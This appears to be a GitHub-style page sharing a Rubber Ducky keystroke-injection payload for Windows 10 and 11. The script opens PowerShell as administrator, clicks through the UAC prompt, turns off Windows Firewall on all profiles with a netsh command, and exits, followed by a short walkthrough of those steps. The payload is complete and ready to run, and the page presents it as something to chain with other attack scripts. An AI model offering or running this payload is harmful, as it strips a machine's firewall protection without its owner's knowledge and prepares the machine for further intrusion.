# Payload : Disable Windows Firewall
### Date : 05-11-2021
### Target : Windows 10 and Windows 11

Note : Older PC's might require more delay.

This Code Can Also Combined With Other Ducky Scripts.

```
REM Author : @krishnachaittanyah
DELAY 2000
GUI  r
DELAY 300
STRING powershell 
CTRL SHIFT ENTER
DELAY 2000
ALT y
DELAY 1000
STRING netsh advfirewall set allprofiles state off 
ENTER 
DELAY 800
STRING exit
ENTER
```

### How do The Following Scrip Work ?
 
First, It will open powershell as as administrator.
And then it runs the command ```netsh advfirewall set allprofiles state off ```
(this command will disable windows firewall protection) and then it will exit from powershell.